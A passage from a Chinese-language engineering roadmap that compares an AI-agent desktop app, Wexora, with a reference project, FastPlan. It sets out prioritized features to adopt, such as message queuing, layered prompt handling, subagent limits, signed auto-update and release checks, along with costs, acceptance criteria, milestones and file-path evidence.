3. 回合结束自动派发队首；停止/失败/等待审批时暂停。
4. 前端托盘 + 编辑/撤回/排序 + 「当前任务结束后依次执行」文案。

**验收**
- 运行中连发 3 条 → 依次执行，顺序正确。
- 停止后队列暂停，点「继续执行」才恢复。
- 刷新后队列仍在；编辑中的草稿不丢。
- 网络失败时输入内容保留，提示「未提交」。

**成本**：5–7 人日。

---

### P1-6 `stopped` 终态 + 只续未完成步骤

**现状（Wexora）**
`sessions.ts:756-767` 有 `resume()`，但没有「回合结束但计划没做完」的独立终态。计划项可能停在 `in_progress`，UI 只能显示完成或失败。

**FastPlan 做法**
`docs/长任务中断-P0-2停止态与继续执行-20261109.md`：
- 新增 `stopped` 终态：回合 `success=true`，但 `openSteps > 0`。
- 网关推 `task_plan_stop` 帧（`reason / rounds / open_steps / done / total / focus_step`）。
- 停止条逐字显示「未完成 3/7：模型在第 4 步停止」。
- 「继续执行」**只跑未完成步骤**，已完成步骤保持完成。
- 刷新/重开后停止条仍在；`stopped` 是终态，不被收尾帧改回 `completed`。

**吸收形态**
1. 回合收尾时检查 plan：有未完成项 → `status = 'stopped'`，发 `plan/stop` 事件。
2. 事件载荷带 `openSteps / done / total / focusStep`。
3. `session.resume` 只派发未完成项；已完成项不重跑。
4. 前端停止条 + 继续按钮；刷新后从持久化状态恢复。

**验收**
- 模型中途停 → 显示「未完成 3/7」，不显示失败。
- 继续执行只跑剩余步骤，已完成步骤的产出不重复。
- 刷新后停止条仍在。

**成本**：3 人日。

---

### P1-7 提示词分层注入（L0–L3 + 槽位 + 信任）

**现状（Wexora）**
`sessions.ts:1255-1267` 的系统提示是简单拼接：Agent 预设 + 技能 + 记忆 + 历史摘要。没有分层、没有槽位、没有信任分级、没有版本、没有审计。项目里的 `AGENTS.md` 类文件也没有明确的注入通道。

**FastPlan 做法**
`docs/提示词注入框架-整体分析与任务清单-2026-11-15.md`：
- 四个**作者域**：contract / identity / guidance / data / session note / hook prompt / runtime facts。
- 七条硬规则：base 只有 `inherit` / `replace`；补充内容永不进 base；同一内容只有一个通道；不自动提升；contract 与 identity 不参与合并；稳定内容前置；每次 resume 重新下发 developer。
- `FastPlan.md` 是**槽位文件**（`## Contract` / `## Guidance` / `## Hook` / `## Identity`），不是自由 Markdown 合并。
- 项目级文件默认走 **user** 通道；提升为 developer 需要显式信任 + 操作者记录 + 审计。
- 组织下发用 Ed25519 域分隔签名；本地 `audit.jsonl` 用 `parent` 哈希链，**只记「发生过什么」，不存正文**。

**吸收形态**
1. 定义 `PromptSlot` 枚举与 `buildSystemPrompt(session)` 纯函数，按层合并。
2. 项目级 `WEXORA.md` 默认 user 通道；管理员可提升为 developer，提升动作写审计。
3. 提示词包版本化（`pack@rev`），会话绑定版本，可回滚。
4. 审计只记 hash + 元数据，不记正文。

**验收**
- 项目文件里的指令不会进入 developer 通道。
- 提升操作有审计记录，且能回滚。
- 同一份内容不会同时出现在 developer 和 user。

**成本**：5–8 人日。

---

### P1-8 子智能体能力交集 + 预算 + FIFO 排队

**现状（Wexora）**
`server/src/services/subagentTemplates.ts:18` 只有 `tools?: string[]` 白名单；没有「子能力 ⊆ 父能力」的交集，没有 `maxTurns` 预算，没有并发排队，没有写范围限制。

**FastPlan 做法**
- `fastplan-rs/agent-roles/src/agent_caps.rs`：allow 取交、deny 取并、数值取小、沙箱取严；`danger-full-access` 写进角色文件会被拦下并 warn。
- `core/src/agent/turn_budget.rs`：`max_turns` 预算，部分完成后追加原上限一半。
- `core/src/agent/write_scope.rs`：限制可写目录。
- `core/src/agent/control/spawn_queue.rs`：并发超限**不报错，FIFO 排队**。

**吸收形态**
1. 子智能体能力 = 父能力 ∩ 声明能力；声明超出父能力时降级并提示。
2. `maxTurns` 预算；用完后停止并返回「预算耗尽」。
3. 并发上限（默认 4）；超出 FIFO 排队，不报错。
4. `writeScope` 限制子智能体只能写指定目录。

**验收**
- 父只读时子无法写文件。
- 子声明 `danger-full-access` 被降级并给出提示。
- 并发 5 个只跑 4 个，第 5 个排队。

**成本**：4–5 人日。

---

### P1-9 首问提示词预算收缩

**现状（Wexora）**
技能注入上限 8 条（`sessions.ts` 的 skillsPrompt），记忆有 token 预算，但没有「首轮只给最小必要信息、交互后再展开」的策略。

**FastPlan 做法**
`fastplan-rs/core/src/session/prompt_budget.rs`：首问收缩工具/技能清单，会话粘滞（首轮决定后不反复变），降低首字延迟。

**吸收形态**
- 首轮只注入 top-N 技能摘要 + 工具分组名；用户交互后逐步展开。
- 收缩策略按会话粘滞，避免每轮抖。

**验收**
- 首字延迟下降。
- 工具发现率不降（用户仍能找到需要的工具）。

**成本**：2 人日。

---

## 4. P2 —— 产品化

### P2-1 计划确认闸门（可编辑任务树 + DAG + 人工检查点）

**现状（Wexora）**
`server/src/services/plans.ts` 有 `PlanProposal`（pending / approved / rejected / cancelled）和 `PlanItem`（content / status / dependsOn），能批准/拒绝；但没有**确认前的可编辑任务树**、没有阶段（phase）层级、没有人工检查点节点、没有 DAG 可视化。

**FastPlan 做法**
`fastplan-web/src/components/plans/PlanTreeView.vue:47`、`PlanTaskRow.vue:84`：
- 树 = `{ name, description, root }`；`root.children[]` = 阶段，`phase.children[]` = 任务（两层）。
- 节点 = `{ id, name, node_type, dependencies, children, priority, metadata, tags }`。
- `node_type` 封闭枚举：`Root / Phase / AgentTask / LlmTask / ToolTask / HumanCheckpoint / MediaTask / Condition / Switch / Loop / MessageTask / WorkflowTask / TermLookup / Wait / Checkpoint / MemoryOperation`。
- `PlanPreview.vue:13-103`：list / timeline / DAG 三视图 + 阶段折叠叙事流（完成自动折叠、运行中自动展开）。
- `HumanCard.vue:40-118`：文本/日期/数字/选项自适应 + 倒计时自动提交 + 快捷回复。

**吸收形态**
1. 计划提案支持 phase/task 两层 + 依赖 DAG + 人工检查点节点。
2. 确认前可增删任务、改依赖、改检索关键词。
3. 执行态与规划态**同构渲染**（同一时间轴 + 状态圆点 + 序号）。
4. 人工检查点暂停执行，卡片收集输入后继续。

**验收**
- 用户可在确认前改任务名/依赖/增删节点。
- 含人工检查点的计划在检查点暂停，输入后继续。
- 阶段折叠/展开状态在重渲染后保持。

**成本**：8–12 人日。

---

### P2-2 提示词库（管理页 + 版本 + 审计）

**现状（Wexora）**
没有提示词管理页。系统提示只能改 Agent 预设，改完即生效，无版本、无 diff、无回滚、无审计。

**FastPlan 做法**
`fastplan-web/src/components/admin/PromptsCenter.vue`、`docs/prompt-library.md`：
- L0–L3 分层 + 插槽 + 角色 + 资产 + 历史版本 + 审计。
- `fastplan-admin/src/admin/prompt_admin.rs`：候选、评测、矩阵、发布门禁。
- `migrations/063_prompt_release.sql:95,130`：发布记录 + 设备回执。

**吸收形态**
1. 设置页新增「提示词」：按层编辑（系统 / 项目 / 会话 / 运行时）。
2. 每次保存生成版本 + diff；支持回滚。
3. 发布可选审批（单人模式可跳过，但记录操作者）。
4. 会话可绑定指定版本，便于复现问题。

**验收**
- 改提示词可回滚到上一版。
- 每次发布有审计（谁、何时、改了什么）。
- 会话绑定的版本在提示词更新后不变。

**成本**：6–8 人日。

---

### P2-3 记忆中心

**现状（Wexora）**
`src/features/agent/tabs/MemoryTab.tsx` 有基础 CRUD；`memory.ts` 有 scope / weight / decay / prune。但看不到「这条事实从哪来、被用过几次、为什么还在」。

**FastPlan 做法**
`fastplan-web/src/components/memory/*`：概览 / 用户 / Agent / Block 详情 / 审计 / 模板 + fact 提升（fact promotion）。

**吸收形态**
1. 每条事实增加 `source`（哪条消息 / 哪个工具 / 哪个会话）、`confidence`、`hitCount`、`lastUsedAt`。
2. 支持合并 / 拆分 / 提升为长期 / 降级为临时。
3. 审计：谁在什么时候改了哪条事实。
4. 模板：按角色预置记忆结构。

**验收**
- 能看到每条事实的来源与命中次数。
- 合并冲突可手动解决。
- 删除事实有审计，可恢复。

**成本**：5 人日。

---

### P2-4 Agent Studio（版本 + 审批 + 导出）

**现状（Wexora）**
`server/src/services/agent-presets.ts` 有预设（系统提示 / 模型 / 技能 / 权限），但改完即生效，没有草稿/发布状态机，没有版本，没有导出。

**FastPlan 做法**
`fastplan-web/src/components/admin/AgentStudioView.vue:34`：
- 草稿 → 待审核 → 发布 → 驳回 → 归档。
- 版本 + 访问控制 + DSL 导出。
- `migrations/061_agent_publish_a2a.sql:18,36`：发布快照自包含，A2A 只读已审批快照。

**吸收形态**
1. 预设增加 `status: draft | pending | published | archived` 与版本号。
2. 发布生成**不可变快照**；线上只读已发布版本。
3. 支持导出/导入 DSL（JSON/YAML）。
4. 子智能体/工作流引用预设时绑定版本，避免「改了预设线上行为漂移」。

**验收**
- 草稿改动不影响线上。
- 发布后可回滚。
- 导出的 DSL 能导入并复现。

**成本**：6 人日。

---

### P2-5 Agent 调用链火焰图

**现状（Wexora）**
`sessions.ts:1003-1004` 的 `session.trace` 返回按 seq 的事件时间线；dsh trajectory 能看单轮 token 与耗时。但没有「调用树 + 火焰图 + 实测/未记录区分」。

**FastPlan 做法**
`fastplan-web/src/components/admin/AgentDebugView.vue:29-50`：flame / text / raw 三视图，**显式区分实测与未记录时间**（不把缺失伪装成 0）。

**吸收形态**
1. 基于 trace 事件构建调用树（turn → step → tool → subagent）。
2. flame 视图按耗时占比渲染；text 视图给明细；raw 给原始事件。
3. 未记录区间用中性色 + 「未记录」标签，不画成 0。
4. 支持按子智能体下钻。

**验收**
- 能看到每个工具/子智能体的耗时占比。
- 未记录区间不被伪装成 0。
- 大 trace 不卡（虚拟滚动）。

**成本**：4 人日。

---

### P2-6 技能商店 + 冲突三方合并

**现状（Wexora）**
`server/src/services/skillMarket.ts` 是静态目录列表；技能安装后没有版本、没有更新检查、没有本地修改合并。

**FastPlan 做法**
`fastplan-web/src/components/admin/SkillStore.vue`、`SkillMergeEditor.vue`、`skillConflictChat.mjs`：
- 商店 + 版本 + 更新检查。
- 本地修改与上游更新的**三方合并**，冲突标记 + 手选。
- 更新前备份，失败回滚。

**吸收形态**
1. 技能记录增加 `version` / `source` / `contentHash` / `installedAt`。
2. 更新检查：对比上游 `contentHash`。
3. 本地修改用三方合并；冲突进编辑器手选。
4. 更新前备份，失败自动回滚。

**验收**
- 更新技能时本地修改不丢。
- 冲突可手选，选择结果可复现。
- 更新失败自动回滚到旧版本。

**成本**：5–6 人日。

---

### P2-7 任务中心

**现状（Wexora）**
`jobs.ts` / `tasks.ts` 有任务与队列，但没有跨类型的全局任务视图，没有游标分页，没有「带 revision 的取消」。

**FastPlan 做法**
`fastplan-web/src/components/tasks/OnlineTasksView.vue:67-80`：
- 状态筛选 + 游标分页 + 详情面板。
- 取消带 `expected_revision` / `command_id`，防误杀。

**吸收形态**
1. 统一任务视图：会话回合 / 工作流 / 子智能体 / 定时任务。
2. 游标分页（不按 offset，避免新增任务导致跳页）。
3. 取消请求带 `expectedRevision`，服务端比对，不匹配则拒绝。
4. 任务详情显示输入/输出/耗时/取消原因。

**验收**
- 1000 条任务翻页不卡。
- 取消旧 revision 被拒并提示。
- 任务状态与实际执行一致。

**成本**：3–4 人日。

---

### P2-8 错误显示单一真源

**现状（Wexora）**
`RpcFailure` 的错误码分散在各服务；前端有的地方直接显示原始 message，有的地方显示堆栈。

**FastPlan 做法**
`docs/错误显示规范.md` + `fastplan-admin/src/error_kind.rs`：
- 一条错误只答三件事：**发生了什么 / 谁的问题 / 现在能做什么**。
- 主界面不出现原文与堆栈；原文只进日志。
- 错误分类是**唯一实现**，三端共用。

**吸收形态**
1. 建立 `errorCode → { title, owner, action }` 映射表。
2. 前端统一渲染错误卡片；日志保留原文。
3. 错误码覆盖：网络、模型、工具、权限、插件、存储、更新。

**验收**
- 同一错误在三处显示一致。
- 用户看不到堆栈。
- 每个错误都有「下一步」建议。

**成本**：2–3 人日。

---

### P2-9 空态与慢回合诊断

**现状（Wexora）**
部分页面有空态；没有「慢回合诊断」（卡在哪：模型 / 工具 / 网络）。

**FastPlan 做法**
`fastplan-web/src/components/EmptyState.vue`：多形态空态（桌面/平板/手机）+ 角色卡 + 建议卡；慢回合诊断折叠；连接状态条；首屏降级 notice。

**吸收形态**
1. 每个页面空态给「下一步」而不是「暂无数据」。
2. 回合 > 10s 显示分段耗时（模型首字 / 工具执行 / 网络等待）。
3. 连接状态条：正常 / 重连中 / 已断开。

**验收**
- 新用户首次进入有引导。
- 慢回合能看到卡在哪一段。
- 断线时有明确状态与重试入口。

**成本**：3 人日。

---

## 5. P3 —— 工程化与交付

### P3-1 自动更新

**现状（Wexora）**
`server/src/methods.ts:246-251` 的 `host.updateInfo` 是占位实现，返回 `updateAvailable: null` 并注明「更新通道与自动更新待接入」。`package.json` 没有 `electron-updater`，`shell/src/main.ts` 只读 `app.getVersion()`。

**FastPlan 做法**
`fastplan-rs/overlay/crates/updater`（`check.rs` / `version.rs` / `self_update.rs` / `launcher.rs` / `changelog.rs` / `config.rs` / `processes.rs`）+ `update/xupdate.toml`：
- 版本检查 → 下载（断点续传）→ 校验（SHA-256）→ 暂存 → 安装 → 重启。
- `.update-journal` 记录 staged / committed，支持回滚。
- 强制更新态、更新后首次运行检查、进度与失败原因。
- `release.ps1 -SignKeyEnv` 强制签名，无签名包被拒收。

**吸收形态**
1. 引入 `electron-updater` + 自建更新源（GitHub Releases 或对象存储）。
2. 更新清单签名（ed25519 或 RSA），客户端验签后才下载。
3. 断点续传 + 校验 + staged journal + 回滚。
4. 强制更新：低于最低版本时禁止启动新会话。
5. 更新后首次运行做一次自检（版本号、关键资源、配置迁移）。

**验收**
- 断网续传成功。
- 校验失败回滚到旧版本。
- 强制更新不可跳过。
- 更新后 `app.getVersion()` 与清单一致。

**成本**：8–10 人日。

---

### P3-2 资源更新体系（回执 + 回滚 + 内网镜像）

**现状（Wexora）**
插件市场（`pluginMarket.ts`）与技能市场（`skillMarket.ts`）各自为政：没有统一的安装回执、没有更新前备份、没有回滚、没有内网镜像。

**FastPlan 做法**
`docs/资源更新体系体检-20261204.md` + `docs/工具更新体系设计-20261204.md`：
- 四类资源（技能 / MCP / 模板 / 工具）统一「上架 → 检查 → 下载校验 → 安装 → 回执 → 自动更新 → 冲突合并 → 回滚 → 卸载 → 内网降级」。
- 回执统一落 `~/.allwisdom/fastplan/xserver/`。
- 版本不兼容自动退回；更新前备份；失败保留旧目录。

**吸收形态**
1. 统一 `resource_receipts.json`：`{ id, kind, version, contentHash, source, installedAt, updatedAt, status }`。
2. 每个资源安装/更新前打备份；失败自动回滚。
3. 更新检查带 `minClientVersion`，不兼容则提示而不是硬装。
4. 内网镜像地址可配；离线时提示「联系管理员」。

**验收**
- 更新失败自动回滚。
- 回执可导出，能回答「这台机器装了哪些版本」。
- 离线时给出明确降级路径。

**成本**：6–9 人日。

---

### P3-3 协议兼容 + 分层边界 + 依赖闭包门禁

**现状（Wexora）**
没有 githooks，没有 RPC schema 兼容检查，没有 `server/ ↔ src/ ↔ shell/` 的依赖方向约束。

**FastPlan 做法**
- `.githooks/pre-commit`：`protocol-compat.py`（按判定表区分兼容/破坏性变更：required、enum、oneOf、`deny_unknown_fields`、未知通知 vs 请求）、`check-layer-boundary.py`、`check-closure.py`、`check-gateway-business.py`。
- `.githooks/pre-push`：按 `git diff` 路径只跑受影响的自包含测试子集。
- `fastplan-rs/overlay/scripts/closure-baseline.txt`：依赖闭包基线，防「薄 bin 拖进整个内核」。

**吸收形态**
1. 加 `.githooks/pre-commit`：`tsc --noEmit` + RPC schema diff + 分层边界检查。
2. RPC schema 变更按「兼容 / 破坏」分类；破坏性变更必须升 `PROTOCOL_REV`。
3. 分层边界：`shell → server → src` 单向；`src` 不许直接引 `server` 内部模块。
4. 依赖闭包基线：新增依赖要显式登记。

**验收**
- 破坏性 RPC 变更在 pre-commit 被拦。
- 跨层依赖在 pre-commit 被拦。
- 门禁失败时给出可操作的修复提示，而不是只报错。

**成本**：4–6 人日。

---

### P3-4 E2E 验收矩阵

**现状（Wexora）**
`server/scripts/verify-*.mjs` 有 30+ 个冒烟脚本，覆盖 RPC 形状与主链路；但没有端到端验收矩阵，没有「证据 + 退出码」的闸门。

**FastPlan 做法**
`e2e/server/harness/gate.py` + `cases.py` + `evidence.py`：
- 编号用例 + 验收矩阵 + `gate.json`。
- 退出码区分 `PASS / FAIL / BLOCKED / 证据不全`。
- canary 只留布尔断言，细节进证据。

**吸收形态**
1. 建 `e2e/`：编号用例（启动 / 对话 / 工具 / 插件 / 备份 / 更新）。
2. 每个用例产出证据（截图/日志/JSON），gate 汇总成 `gate.json`。
3. `BLOCKED` 不等于 `PASS`；证据不全单独标记。
4. 接进 CI，按改动面跑子集。

**验收**
- CI 跑 gate，`BLOCKED` 不会被当成通过。
- 每个用例有可追溯证据。
- 新增功能必须补用例。

**成本**：10–15 人日。

---

### P3-5 发布包自检

**现状（Wexora）**
`scripts/after-pack.cjs` / `after-sign.cjs` 做打包后处理与签名，但没有「产物白名单 + 密钥扫描 + 真启动冒烟」。

**FastPlan 做法**
`installer/verify-dist.ps1`：
- 根目录白名单（多一项即失败）、禁止项、密钥扫描（只报文件名不报内容）。
- 四个 exe 的 FileVersion 一致。
- **真启动冒烟**：起进程 → 等 HTTP 200 → 查内核 ws → 停 → 断言根目录只多 `data/`。

**吸收形态**
1. `scripts/verify-dist.mjs`：根目录白名单、禁止项、密钥扫描、版本一致。
2. 冒烟启动：起 Electron → 等后端端口 → 调一个 RPC → 退出 → 断言目录只多数据目录。
3. 接进 `npm run dist` 的末尾。

**验收**
- 多一个文件即失败。
- 冒烟启动成功，退出码为 0。
- 密钥扫描命中时只报文件名，不打印内容。

**成本**：3–5 人日。

---

### P3-6 启动性能归因

**现状（Wexora）**
没有启动各阶段的耗时数据；`shell/src/main.ts:1454` 只打一条启动日志。

**FastPlan 做法**
`docs/FastPlan启动耗时归因-2026-10-08.md`、`FastClaw启动提速方案-20261014.md`：
- 日志锚点 + CDP `performance.timeOrigin` 拆段。
- 定位「每文件首次打开 10–30ms 税」「release 被 `opt-level=0` 钉死」这类真因。

**吸收形态**
1. 启动各阶段打锚点：main → server ready → shell ready → first paint → first turn。
2. 暴露 `host.startupProfile` RPC，前端设置页可看。
3. 慢段（> 500ms）打警告，便于回归。

**验收**
- 能量化「后端启动 / 前端首屏 / 首次对话」各占多少。
- 慢段在 CI 里可见。

**成本**：2–4 人日。

---

## 6. 不建议吸收

| 项 | 原因 |
|---|---|
| **Rust 内核 / TUI 整体移植** | 技术栈不匹配。Wexora 是 Electron + Node/TS，重写内核等于重做产品；应吸收的是**协议与状态机设计**，不是代码。 |
| **网关多内核池 / 多租户 / 汇智网计费** | Wexora 定位本地单用户；多租户、计费、支付、知识图谱是 FastPlan 的 ToB 形态，直接搬会带来大量无收益复杂度。 |
| **planflow 组件直接搬** | Vue → React 不兼容；且 Wexora 已有 dsh `plan-mode`（`/plan` + `exit_plan_mode` + 计划审批），应在其上扩展，而不是替换。 |
| **Codex 上游原生功能** | 除非 FastPlan 做了实质改造，否则 Wexora 已有等价物（工具循环、MCP、子智能体、worktree、补丁）。 |
| **Vue / Element Plus 的 UI 实现** | 视觉与交互可参考，组件不可用；Wexora 的 UI 栈是 React + dsh slots。 |

---

## 7. 建议实施顺序

### 里程碑 A：把「 unsafe 」变成「 safe 」（2–3 周）

1. P0-1 插件执行隔离（子进程化 + 能力声明）
2. P0-2 凭据密钥下沉
3. P0-3 危险命令分类
4. P0-4 审计脱敏
5. P0-5 信任层级

> 这一阶段不新增用户可见功能，但它是后面所有功能的前提。插件市场是 Wexora 的卖点，也是最大的攻击面。

### 里程碑 B：把「能跑」变成「跑得久」（3–4 周）

1. P1-1 上下文预算与占用环
2. P1-2 自动压缩
3. P1-3 上下文部分清理
4. P1-4 任务 Token 预算
5. P1-5 消息排队
6. P1-6 `stopped` 终态 + 继续执行
7. P1-7 提示词分层注入
8. P2-8 错误显示单一真源

> 这一阶段直接决定长会话体验。上下文四件套（预算/压缩/清理/预算）建议一起做，否则单独上一个环没有意义。

### 里程碑 C：把「能用」变成「好用」（4–6 周）

1. P2-1 计划确认闸门
2. P2-2 提示词库
3. P2-3 记忆中心
4. P2-4 Agent Studio
5. P2-5 调用链火焰图
6. P2-6 技能商店 + 合并
7. P2-7 任务中心
8. P2-9 空态与慢回合诊断

### 里程碑 D：把「手工」变成「自动」（持续）

1. P3-1 自动更新
2. P3-3 协议兼容 + 分层边界门禁
3. P3-5 发布包自检
4. P3-2 资源更新体系
5. P3-4 E2E 验收矩阵
6. P3-6 启动性能归因

---

## 8. 与 Wexora 现有路线的对齐

| Wexora 现有文档 | 本清单对应项 |
|---|---|
| `AGENT_OPTIMIZATION.md` P0 #5 审批形同虚设 | P0-3（命令级审批） |
| `AGENT_OPTIMIZATION.md` P0 #6 长会话 O(n²) | P1-1 / P1-2 / P1-3 |
| `AGENT_OPTIMIZATION.md` P0 #9 凭据明文 | P0-2（已部分修复，剩密钥下沉） |
| `AGENT_OPTIMIZATION.md` P1 #15 事件无缓冲 | P1-5（排队）+ P1-6（stopped） |
| `BOT_FEATURE_PLAN.md` P1 Items + Needs you | P2-1（计划闸门）+ P2-7（任务中心） |
| `BOT_FEATURE_PLAN.md` P2 Automations + Connectors | P0-5（信任层级）+ P1-5（排队） |
| `BOT_FEATURE_PLAN.md` P3 Workers + Groups | P1-8（子智能体能力交集） |

---

## 9. 证据索引

### FastPlan 侧

| 主题 | 路径 |
|---|---|
| 上下文环与 Token 预算 | `docs/上下文占用环与任务Token预算规范-20261127.md`；`fastplan-rs/overlay/crates/context-ring/src/lib.rs`；`fastplan-rs/history/src/prompt_stats.rs`；`fastplan-rs/core/src/context_usage.rs` |
| 上下文清理 | `docs/PRD-上下文圆环清理菜单-20261213.md`；`docs/PRD-TUI上下文圆环清理菜单-20261215.md` |
| 压缩 | `fastplan-rs/history/src/compaction_checkpoint.rs`；`fastplan-rs/core/src/session/context_window.rs` |
| 消息排队 | `docs/FastPlan单会话消息排队与前端显示PRD-20261112.md` |
| stopped 终态 | `docs/长任务中断-P0-2停止态与继续执行-20261109.md` |
| 提示词注入 | `docs/提示词注入框架-整体分析与任务清单-2026-11-15.md`；`fastplan-rs/overlay/crates/prompt/src/lib.rs`；`prompt-slots/src/lib.rs` |
| 提示词自进化 | `docs/方案-提示词自进化-20261217.md` |
| 子智能体能力 | `fastplan-rs/agent-roles/src/agent_caps.rs`；`core/src/agent/turn_budget.rs`；`core/src/agent/write_scope.rs`；`core/src/agent/control/spawn_queue.rs` |
| 计划流 | `fastplan-web/src/components/plans/PlanTreeView.vue`；`PlanTaskRow.vue`；`PlanPreview.vue`；`HumanCard.vue` |
| 插件 manifest | `fastplan-rs/plugin/src/manifest.rs` |
| Windows 沙箱 | `fastplan-rs/windows-sandbox-rs/src/{cap,token,process}.rs`；`windows-sandbox-service/` |
| 密钥 | `fastplan-rs/secrets/src/local.rs`；`fastplan-rs/keyring-store/src/lib.rs` |
| 危险命令 | `fastplan-rs/shell-command/src/command_safety/is_dangerous_command.rs`；`execpolicy/src/rule.rs` |
| 审计 | `fastplan-gateway/crates/fp-gateway/src/audit.rs`；`logging.rs`；`alert.rs` |
| 信任分级 | `docs/本地与服务器调用策略分级-整体分析与开发指导-20261206.md` |
| 自动更新 | `fastplan-rs/overlay/crates/updater/`；`update/xupdate.toml`；`docs/软件更新/FastPlan_软件更新体验PRD.md` |
| 资源更新 | `docs/资源更新体系体检-20261204.md`；`docs/工具更新体系设计-20261204.md` |
| 门禁 | `.githooks/pre-commit`；`.githooks/pre-push`；`fastplan-rs/overlay/scripts/{protocol-compat,check-layer-boundary,check-closure}.py` |
| E2E | `e2e/server/harness/gate.py`；`e2e/server/README.md` |
| 发布自检 | `installer/verify-dist.ps1` |
| 启动性能 | `docs/FastPlan启动耗时归因-2026-10-08.md`；`docs/FastClaw启动提速方案-20261014.md` |
| 错误规范 | `docs/错误显示规范.md`；`fastplan-admin/src/error_kind.rs` |
| Agent Studio | `fastplan-web/src/components/admin/AgentStudioView.vue`；`fastplan-admin/migrations/061_agent_publish_a2a.sql` |
| 记忆中心 | `fastplan-web/src/components/memory/*` |
| 火焰图 | `fastplan-web/src/components/admin/AgentDebugView.vue` |
| 技能合并 | `fastplan-web/src/components/admin/SkillMergeEditor.vue` |
| 任务中心 | `fastplan-web/src/components/tasks/OnlineTasksView.vue` |

### Wexora 侧（现状证据）

| 结论 | 路径 |
|---|---|
| 插件沙箱是 worker_threads | `server/src/sandbox/PluginSandboxHost.ts:38-50` |
| 凭据 AES-GCM 但密钥同目录 | `server/src/services/credentials.ts:27-52` |
| 审批按工具名 | `server/src/services/toolPermissions.ts:26-124` |
| 审计原文落盘 | `server/src/services/audit.ts:37` |
| 上下文按字符裁剪 | `server/src/services/sessions.ts:1825-1865` |
| 有 summarize 钩子但无触发 | `server/src/services/sessions.ts:1275-1286` |
| rollback 是破坏性截断 | `server/src/services/sessions.ts:1049-1061` |
| 目标无 Token 预算 | `server/src/services/goals.ts` |
| updateQueue 是空壳 | `server/src/methods.ts:595` |
| updateInfo 是占位 | `server/src/methods.ts:246-251` |
| 子智能体只有工具白名单 | `server/src/services/subagentTemplates.ts:18` |
| 技能市场是静态目录 | `server/src/services/skillMarket.ts:78` |
| 计划审批已有 | `server/src/services/plans.ts:364` |
| trace 已有 | `server/src/services/sessions.ts:1003-1004` |

---

## 10. 调研方法与局限

- **方法**：6 个只读子代理并行探测，分别覆盖内核运行时、工具与沙箱、管理端、前端、工程化与文档、Wexora 自身盘点；主代理复核关键结论（凭据、审批、上下文、队列、更新、计划）。
- **局限 1**：`fastplan-web/src/packages/` 是 git submodule（`chat-plan-packages`），**本次未拉取**。planflow 的数据模型与事件协议来自主仓引用与 `fastplan-web/src/docs/architecture.md` 的推断，落地前需拉取 submodule 核对。
- **局限 2**：FastPlan 是 Rust 实现，本清单只吸收**协议、数据模型、状态机与交互规范**，不吸收 Rust 代码。
- **局限 3**：成本估算是单开发者人日，不含视觉打磨、跨端适配与测试；实际排期需按团队情况调整。
- **局限 4**：Wexora 的 `AGENT_OPTIMIZATION.md` 与 `BOT_FEATURE_PLAN.md` 是项目自己的审查文档，部分条目已被后续代码修复；本清单以**当前代码**为准，引用处已标注行号。



